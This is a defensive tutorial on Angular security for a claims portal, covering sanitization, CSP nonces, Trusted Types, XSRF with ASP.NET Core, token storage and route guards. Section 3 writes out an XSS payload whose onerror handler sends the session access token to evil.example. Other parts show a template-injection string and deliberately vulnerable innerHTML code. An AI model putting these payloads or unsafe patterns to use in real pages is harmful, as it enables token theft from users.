# Security in Angular

What Angular protects you from automatically and what it does not: contextual escaping and sanitization, the danger of `bypassSecurityTrust*`, Trusted Types, Content Security Policy with nonces, XSRF protection with ASP.NET Core, token storage, template injection, third-party scripts, dependency auditing, and why route guards are not a security boundary.

## 1. The Front-End Threat Model

Everything in the browser is under the user's control: they can read your bundles, edit memory, replay requests and call the API directly. So:

- **The server is the security boundary.** The ASP.NET Core Claims API must authenticate every request, authorise every action (only `ClaimsOfficer`/`Admin` can approve), and validate every input.
- **The front end's job** is to not make things worse: avoid XSS, protect tokens, avoid leaking data, and help the server with XSRF and CSP.

| Threat | Angular helps by | You must still |
| --- | --- | --- |
| XSS (cross-site scripting) | Escaping interpolation, sanitizing HTML/URLs/styles | Never bypass sanitization with untrusted data; add CSP |
| CSRF / XSRF | `HttpClient` XSRF cookie-to-header support | Configure the server to validate; use SameSite cookies |
| Token theft | Nothing directly | Choose storage carefully; short-lived tokens |
| Template injection | AOT compilation (no runtime template compiler) | Never build templates from user input |
| Supply chain | Nothing directly | Audit dependencies, lock files, SRI |
| Broken access control | Guards improve UX only | Enforce on the API |

**Coming from C#:** Razor encodes `@model.Name` by default and `Html.Raw` bypasses it. Angular is the same: `{{ }}` encodes, and `bypassSecurityTrustHtml` is the `Html.Raw` you should rarely use.

## 2. Built-in XSS Protection

Angular treats **all values as untrusted by default**. How a value is made safe depends on where it is bound (the security context).

| Context | Example binding | What Angular does |
| --- | --- | --- |
| Text / interpolation | `{{ claim.patientName }}` | Sets `textContent`: HTML is shown as text, never parsed |
| Attribute / property (normal) | `[title]="name"` | Set as a property value; no parsing |
| HTML | `[innerHTML]="notes"` | **Sanitizes**: removes `<script>`, event handlers (`onerror`), `javascript:` URLs, unknown dangerous elements |
| URL | `[href]="link"`, `[src]="img"` | **Sanitizes**: unsafe schemes like `javascript:` are prefixed with `unsafe:` |
| Style | `[style]="..."` | Values are set through the CSSOM (`style.setProperty`), not as raw CSS text |
| Resource URL | `<iframe [src]>`, `<script [src]>` | **Blocked** unless explicitly trusted: Angular cannot sanitize code |

When Angular modifies a value it logs a dev-mode warning: "WARNING: sanitizing HTML stripped some content".

**Why this works:** templates are compiled ahead of time; data is only ever placed into the DOM through these safe sinks. As long as you use Angular bindings, data cannot become code.

## 3. A Malicious Patient Name

An attacker submits a claim with this patient name through the API:

```text
Ravi <img src=x onerror="fetch('https://evil.example/steal?t='+sessionStorage.getItem('accessToken'))">
```

**Interpolation: safe**

```html
<td>{{ claim.patientName }}</td>
```

Renders literally as text: `Ravi <img src=x onerror=...>`. No image, no script.

**`[innerHTML]`: sanitized**

```html
<td [innerHTML]="claim.patientName"></td>
```

Angular keeps `Ravi <img src="x">` but strips the `onerror` attribute. No script runs. (The broken image still appears, which is why you should not use `innerHTML` for plain data at all.)

**Direct DOM access: vulnerable**

```ts
// NEVER do this
this.el.nativeElement.innerHTML = claim.patientName;          // executes onerror
this.renderer.setProperty(el, 'innerHTML', claim.patientName); // also unsanitized
document.write(...);                                          // same
```

Angular cannot protect code that bypasses its bindings. `ElementRef.nativeElement` and `Renderer2.setProperty` with `innerHTML` are both raw sinks.

**Bypassed sanitization: vulnerable**

```ts
// NEVER do this with user data
safeName = this.sanitizer.bypassSecurityTrustHtml(claim.patientName);
```

```html
<td [innerHTML]="safeName"></td>   <!-- onerror runs; token stolen -->
```

**Defence in depth:** the API should also validate input (a patient name should match a reasonable pattern) and encode on output in any server-rendered views or emails.

## 4. `DomSanitizer` and `bypassSecurityTrust*`

`DomSanitizer` has two kinds of methods.

| Method | Does |
| --- | --- |
| `sanitize(SecurityContext.HTML, value)` | Cleans a value, the same way bindings do; use when you need a sanitized string in code |
| `bypassSecurityTrustHtml(value)` | Marks a value as trusted: Angular will **not** sanitize it |
| `bypassSecurityTrustUrl` / `ResourceUrl` / `Style` / `Script` | Same for other contexts |

**When bypassing is acceptable:** the value is a constant you wrote, or comes from a fully trusted source and has already been sanitized by a robust library. Example: embedding a fixed report URL in an iframe.

```ts
import { Component, inject } from '@angular/core';
import { DomSanitizer, SafeResourceUrl } from '@angular/platform-browser';

@Component({
  selector: 'app-claim-report',
  template: `<iframe [src]="reportUrl" title="Monthly claims report"></iframe>`,
})
export class ClaimReportComponent {
  private sanitizer = inject(DomSanitizer);
  // Constant, allow-listed origin. Never concatenate user input into this.
  reportUrl: SafeResourceUrl = this.sanitizer.bypassSecurityTrustResourceUrl(
    'https://reports.internal.example/embed/claims-monthly',
  );
}
```

**Rich text from users (claim notes with formatting):** let Angular's `[innerHTML]` sanitizer handle it, or sanitize with DOMPurify and then trust:

```ts
import DOMPurify from 'dompurify';

notesHtml = computed(() =>
  this.sanitizer.bypassSecurityTrustHtml(
    DOMPurify.sanitize(this.claim().notes ?? '', { ALLOWED_TAGS: ['b', 'i', 'p', 'ul', 'li', 'br'] }),
  ),
);
```

**Code review rule:** every `bypassSecurityTrust*` call needs a comment explaining why the input is trusted. Search for them in reviews: `grep -r "bypassSecurityTrust" src/`.

## 5. Trusted Types

Trusted Types is a browser feature (Chromium-based browsers, with growing support elsewhere) that makes dangerous DOM sinks like `innerHTML` reject plain strings. Only values created by an approved **policy** are accepted. It turns DOM XSS into a policy violation instead of an exploit.

Angular supports Trusted Types: its sanitizer and bypass methods create values through policies named `angular` and `angular#bypass-security`.

```text
Content-Security-Policy: trusted-types angular angular#bypass-security; require-trusted-types-for 'script';
```

- `require-trusted-types-for 'script'` enforces Trusted Types for script-injection sinks.
- Allowing only `angular` (not `angular#bypass-security`) forbids all `bypassSecurityTrust*` calls at runtime: a strong setting if you never bypass.
- Policy `angular#unsafe-bypass` covers some other internal uses (hedge: check the Angular security guide for the exact policy names your version needs, e.g. for `@defer`/JIT).
- Start with `Content-Security-Policy-Report-Only` to see violations without breaking the app.

## 6. Content Security Policy

CSP is an HTTP response header telling the browser which sources of script, style, images and connections are allowed. Even if an attacker injects markup, inline scripts and scripts from other origins will not run.

**A CSP for the Claims Portal (set by the web server, not Angular)**

```text
Content-Security-Policy:
  default-src 'self';
  script-src 'self' 'nonce-{RANDOM}';
  style-src 'self' 'nonce-{RANDOM}';
  img-src 'self' data:;
  connect-src 'self' https://localhost:7080;
  font-src 'self';
  frame-ancestors 'none';
  base-uri 'self';
  form-action 'self';
  object-src 'none';
```

**The nonce problem:** Angular inserts inline `<style>` elements for component styles at runtime, and the CLI may inline critical CSS into `index.html`. A strict `style-src` without `'unsafe-inline'` blocks them unless they carry the nonce.

**Angular's nonce support (v16+; hedge on details per version)**

```html
<!-- index.html: server replaces the placeholder with a fresh random value per response -->
<app-root ngCspNonce="{RANDOM}"></app-root>
```

```ts
// Or provide it in code (e.g. when SSR generates the nonce)
import { CSP_NONCE } from '@angular/core';

bootstrapApplication(AppComponent, {
  providers: [{ provide: CSP_NONCE, useValue: globalThis.myRandomNonceValue }],
});
```

Angular then adds `nonce="..."` to the `<style>` elements it creates. Recent CLI versions can also add the nonce to the inline critical-CSS and event-replay scripts when `ngCspNonce` is present, and can generate **hash-based** CSP for prerendered/SSR pages (an `autoCsp` option in v20, experimental; hedge).

**Rules**

- The nonce must be random and **unique per response**; a fixed nonce in a static `index.html` defeats the purpose. That needs a server (Nginx `sub_filter`, ASP.NET Core middleware, or Angular SSR) to inject it.
- Avoid `'unsafe-eval'`: AOT-compiled Angular does not need it.
- The inline theme script from Styling & Theming needs the nonce or a `'sha256-...'` hash.
- `frame-ancestors 'none'` also prevents clickjacking (older equivalent: `X-Frame-Options: DENY`).

## 7. XSRF Protection in `HttpClient`

**CSRF** tricks a logged-in user's browser into sending a request to your API with their cookies. It matters when **cookies** carry authentication. If the API uses bearer tokens in an `Authorization` header (as the Claims Portal does), the browser never attaches them automatically, so classic CSRF does not apply.

When you do use cookie auth (for example a BFF pattern), Angular's `HttpClient` implements the double-submit pattern:

1. Server sets a readable cookie (default name `XSRF-TOKEN`).
2. On mutating requests (`POST`, `PUT`, `DELETE`, `PATCH`) to **relative URLs** (same origin), Angular reads the cookie and sends header `X-XSRF-TOKEN`.
3. Server compares the header with the token it expects.

```ts
// app.config.ts
provideHttpClient(
  withInterceptors([authInterceptor]),
  withXsrfConfiguration({
    cookieName: 'XSRF-TOKEN',          // default
    headerName: 'X-XSRF-TOKEN',        // default
  }),
  // withNoXsrfProtection(),           // turn it off (only if not using cookies)
);
```

**ASP.NET Core antiforgery uses different defaults**, so align the names:

```csharp
// Program.cs (Claims API)
builder.Services.AddAntiforgery(o => o.HeaderName = "X-XSRF-TOKEN");

app.MapGet("/api/antiforgery", (IAntiforgery af, HttpContext ctx) =>
{
    var tokens = af.GetAndStoreTokens(ctx);
    ctx.Response.Cookies.Append("XSRF-TOKEN", tokens.RequestToken!,
        new CookieOptions { HttpOnly = false, Secure = true, SameSite = SameSiteMode.Strict });
    return Results.NoContent();
});
```

| | Angular default | ASP.NET Core default |
| --- | --- | --- |
| Cookie read by JS | `XSRF-TOKEN` | You append it yourself (antiforgery's own cookie is `.AspNetCore.Antiforgery.*`, HttpOnly) |
| Header | `X-XSRF-TOKEN` | `RequestVerificationToken` (change with `HeaderName`) |

- Angular **does not** send the header for absolute URLs (`https://localhost:7080/api/...`), to avoid leaking the token to other origins. With a cross-origin API, either serve the API under the same origin via a proxy, or attach the header in your own interceptor for your API's origin only.
- `SameSite=Lax`/`Strict` cookies already block most CSRF; XSRF tokens are the second layer.

## 8. Safe Token Storage

| Storage | XSS can read it? | CSRF risk | Survives reload | Notes |
| --- | --- | --- | --- | --- |
| Memory (service field / signal) | Only while the page runs | No | No | Safest for access tokens; refresh on reload |
| `sessionStorage` | Yes | No | Per tab | Common compromise |
| `localStorage` | Yes | No | Yes, indefinitely | Easiest to steal and longest-lived; avoid for tokens |
| HttpOnly `Secure` `SameSite` cookie | No | Yes (mitigate with SameSite + XSRF) | Yes | Best for refresh tokens; needs same-site API or BFF |

**Recommended for the Claims Portal**

- Access token (short-lived, e.g. 15 min) in memory in `AuthService`.
- Refresh token in an HttpOnly, Secure, SameSite=Strict cookie set by the API; `POST /api/auth/refresh` gets a new access token on startup and before expiry.
- Or use a **BFF** (backend-for-frontend): the server holds tokens and the browser only has a session cookie. This is what many security teams now recommend for SPAs.
- Whatever you choose, XSS defeats it eventually (an attacker running script can make requests as the user). Preventing XSS is the real protection.
- Clear tokens and cached data on logout; never put tokens in URLs (they end up in logs and the `Referer` header).

Details of the login flow are in Authentication & Authorization.

## 9. Avoiding Template Injection

Angular's AOT compiler turns templates into JavaScript at build time. Production apps do not ship the template compiler, so user input cannot become a template... unless you deliberately reintroduce it.

**Never:**

- Build a component's `template` string from user input and compile it at runtime (JIT compilation with `@angular/compiler` in the browser).
- Render server-generated HTML that contains `{{ }}` through any Angular compiler.
- Use server-side templating (Razor, etc.) to inject user data inside the Angular template in `index.html` (an attacker's `{{ constructor.constructor('alert(1)')() }}` style payload targets exactly this mix of server templates and client templates).

**Do:**

- Keep templates static; put user data only in bindings.
- For dynamic UIs, choose from known components (`NgComponentOutlet`, `ViewContainerRef.createComponent`) based on data, never generate markup.
- Treat markdown or rich text as data: render to HTML with a library, then let Angular sanitize it.

## 10. Third-Party Scripts and SRI

Every script you load (analytics, chat widgets, CDN libraries) runs with full access to your page, including tokens in memory.

- Prefer bundling npm packages over CDN `<script>` tags.
- For unavoidable CDN scripts, use **Subresource Integrity** so a tampered file is rejected:

```html
<script src="https://cdn.example.com/widget.min.js"
        integrity="sha384-AbC123...base64hash"
        crossorigin="anonymous"></script>
```

- The CLI can add SRI to your own bundles: `"subresourceIntegrity": true` in the build options (useful when bundles are served from a CDN).
- Keep third-party scripts off sensitive pages (approve/reject screens) and restrict them with CSP `script-src`.
- Review what data analytics tools collect: claim and patient data is sensitive health information (DPDP Act in India).

## 11. Dependency Auditing

```bash
npm audit                         # known vulnerabilities in the dependency tree
npm audit --omit=dev              # only production dependencies
npm outdated                      # what's behind
ng update                         # Angular packages with migrations
npm ci                            # install exactly from package-lock.json in CI
```

- Commit `package-lock.json` and use `npm ci` in pipelines.
- Enable Dependabot or Renovate for update pull requests, and GitHub's secret scanning.
- Stay on a supported Angular version: each major gets about 18 months of support (6 months active, 12 months LTS). Security fixes only land in supported versions.
- Be wary of tiny, unmaintained packages; each is a supply-chain risk. Check download counts, maintainers and recent activity.

## 12. Route Guards Are UX, Not Security

```ts
export const officerGuard: CanActivateFn = () =>
  inject(AuthService).hasRole('ClaimsOfficer') || inject(Router).createUrlTree(['/forbidden']);
```

This guard stops a Viewer from **seeing** the approve screen. It does not stop them from:

- Editing the JavaScript in DevTools to return `true`.
- Calling `POST https://localhost:7080/api/claims/1002/approve` with curl and their own token.
- Downloading the lazy chunk and reading its code.

**So the API must enforce the same rule:**

```csharp
app.MapPost("/api/claims/{id}/approve", ApproveClaim)
   .RequireAuthorization(p => p.RequireRole("ClaimsOfficer", "Admin"));
```

Also: hiding a button with `@if (auth.hasRole('ClaimsOfficer'))` is a UX choice, not access control. Never ship secrets (API keys with write access, connection strings) in `environment.ts`: everything in the bundle is public. Lazy chunks are downloadable by anyone who knows the URL, so do not put sensitive logic or data in them.

## 13. Security Checklist

| Area | Check |
| --- | --- |
| XSS | Use `{{ }}` and bindings; no `nativeElement.innerHTML`, `document.write` or `Renderer2.setProperty(el, 'innerHTML')` with data |
| Sanitization | Every `bypassSecurityTrust*` call reviewed and justified; never with user input |
| Rich text | Sanitized by Angular or DOMPurify with an allow-list |
| CSP | Strict CSP with per-response nonce; no `'unsafe-eval'`; `frame-ancestors 'none'` |
| Trusted Types | Enabled (report-only first) |
| XSRF | Needed only for cookie auth; header/cookie names match ASP.NET Core |
| Tokens | Access token in memory; refresh token in HttpOnly cookie or BFF; none in URLs or `localStorage` |
| Templates | AOT only; no runtime compilation; no server templating inside Angular templates |
| Third-party | Minimal scripts, SRI on CDN files, none on sensitive pages |
| Dependencies | `npm audit`, lock file, `npm ci`, supported Angular version |
| Access control | Every rule enforced by the API; guards for UX only |
| Secrets | Nothing secret in `environment.ts` or the bundle |
| Transport | HTTPS everywhere, HSTS on the server |
| Data | No patient data in logs, analytics, error trackers or transfer state |

## 14. Practice

**1. A colleague wrote `this.el.nativeElement.innerHTML = this.claim().notes`. What is wrong and how do you fix it?** It bypasses Angular's sanitizer and enables XSS. Use `<div [innerHTML]="claim().notes"></div>` (sanitized), or plain `{{ }}` if formatting is not needed.

**2. Why does `<a [href]="userLink">` render `unsafe:javascript:alert(1)`?** Angular's URL sanitizer prefixes unsafe schemes with `unsafe:` so the link cannot run script. Do not bypass it; validate links to `https:` on input.

**3. Configure `HttpClient` to work with an ASP.NET Core API expecting header `X-CSRF-TOKEN` and cookie `CSRF-TOKEN`.**

```ts
provideHttpClient(withXsrfConfiguration({ cookieName: 'CSRF-TOKEN', headerName: 'X-CSRF-TOKEN' }));
```

**4. Write a CSP line that allows API calls only to the Claims API and the same origin.**

```text
connect-src 'self' https://localhost:7080;
```

**5. A Viewer approved a claim using Postman. Which fix is required?** Add role-based authorization to the approve endpoint on the API (`RequireRole("ClaimsOfficer", "Admin")`). The Angular guard cannot prevent direct API calls.

## 15. Important Points, Cheat Sheet, Checklist and Interview Questions

**Important points**

- The API is the security boundary; the front end must avoid XSS and protect tokens.
- Angular escapes interpolation and sanitizes HTML, URL and style bindings; resource URLs are blocked unless trusted.
- Direct DOM writes (`nativeElement.innerHTML`) bypass Angular's protection.
- `bypassSecurityTrust*` disables sanitization: only for constants or already-sanitized trusted content.
- Trusted Types and a strict CSP with per-response nonces add defence in depth.
- `ngCspNonce` / `CSP_NONCE` let Angular add nonces to its inline styles.
- XSRF protection matters for cookie auth; match Angular's `XSRF-TOKEN`/`X-XSRF-TOKEN` with ASP.NET Core's antiforgery settings; relative URLs only.
- Keep access tokens in memory, refresh tokens in HttpOnly cookies, or use a BFF.
- Never compile templates from user input.
- Use SRI for CDN scripts, audit dependencies and stay on a supported Angular version.
- Guards and hidden buttons are UX; enforce authorization on the server.

**Cheat sheet**

```ts
// Safe
// {{ claim.patientName }}   [innerHTML]="notes"   [href]="url"    (sanitized)
// Unsafe
// el.nativeElement.innerHTML = x;   sanitizer.bypassSecurityTrustHtml(userInput);
const clean = inject(DomSanitizer).sanitize(SecurityContext.HTML, html);
const trusted = inject(DomSanitizer).bypassSecurityTrustResourceUrl(CONSTANT_URL);
// CSP nonce: <app-root ngCspNonce="{RANDOM}">  or  { provide: CSP_NONCE, useValue: nonce }
// Trusted Types: require-trusted-types-for 'script'; trusted-types angular angular#bypass-security;
provideHttpClient(withXsrfConfiguration({ cookieName: 'XSRF-TOKEN', headerName: 'X-XSRF-TOKEN' }));
// ASP.NET Core: services.AddAntiforgery(o => o.HeaderName = "X-XSRF-TOKEN");
// <script src="..." integrity="sha384-..." crossorigin="anonymous">
// "subresourceIntegrity": true   (angular.json build options)
// npm audit --omit=dev   npm ci   ng update
```

**Checklist**

- [ ] Explain the Angular security contexts and what each does
- [ ] Find and justify every `bypassSecurityTrust*` call in the codebase
- [ ] Remove any direct `innerHTML` writes through `ElementRef` or `Renderer2`
- [ ] Add a CSP header with a per-response nonce and `ngCspNonce`
- [ ] Try Trusted Types in report-only mode
- [ ] Decide whether XSRF protection is needed and align names with ASP.NET Core
- [ ] Move the access token to memory and the refresh token to an HttpOnly cookie
- [ ] Verify the API enforces roles for approve/reject
- [ ] Run `npm audit` and set up automated dependency updates

**Interview questions (short answers)**

1. **How does Angular prevent XSS?** It treats values as untrusted, escapes interpolation and sanitizes values bound to HTML, URL and style contexts.
2. **Is `[innerHTML]` safe?** Angular sanitizes it, removing scripts and event handlers, but it is still best avoided for plain data.
3. **What does `bypassSecurityTrustHtml` do?** Marks a value as trusted so Angular skips sanitization; using it with user input creates XSS.
4. **When is direct DOM access dangerous?** Writing data to `innerHTML` via `nativeElement` or `Renderer2` bypasses sanitization.
5. **What is Trusted Types?** A browser feature that requires dangerous sinks to receive policy-created values; Angular supports it with the `angular` policies.
6. **How does Angular work with a strict CSP?** Provide a per-request nonce via `ngCspNonce` or `CSP_NONCE` so Angular's inline styles are allowed; AOT needs no `unsafe-eval`.
7. **How does `HttpClient` protect against XSRF?** It copies the `XSRF-TOKEN` cookie into an `X-XSRF-TOKEN` header on same-origin mutating requests.
8. **Why might XSRF not work with an ASP.NET Core API?** Header/cookie names differ, or the API is on another origin and Angular skips absolute URLs.
9. **Do bearer-token APIs need XSRF protection?** Not for the bearer token itself, since browsers do not attach headers automatically; cookie-based auth does.
10. **Where should tokens be stored?** Access tokens in memory; refresh tokens in HttpOnly Secure SameSite cookies, or use a BFF.
11. **What is template injection?** User input being treated as an Angular template; avoid runtime compilation and mixing server templating with Angular templates.
12. **What is SRI?** An `integrity` hash on script/link tags so the browser rejects modified files.
13. **Are route guards security?** No, they improve UX; the API must enforce authorization.
14. **Can you keep API secrets in `environment.ts`?** No, everything in the bundle is readable by users.
15. **How do you keep dependencies secure?** Lock files with `npm ci`, `npm audit`, automated updates, and staying on a supported Angular version.
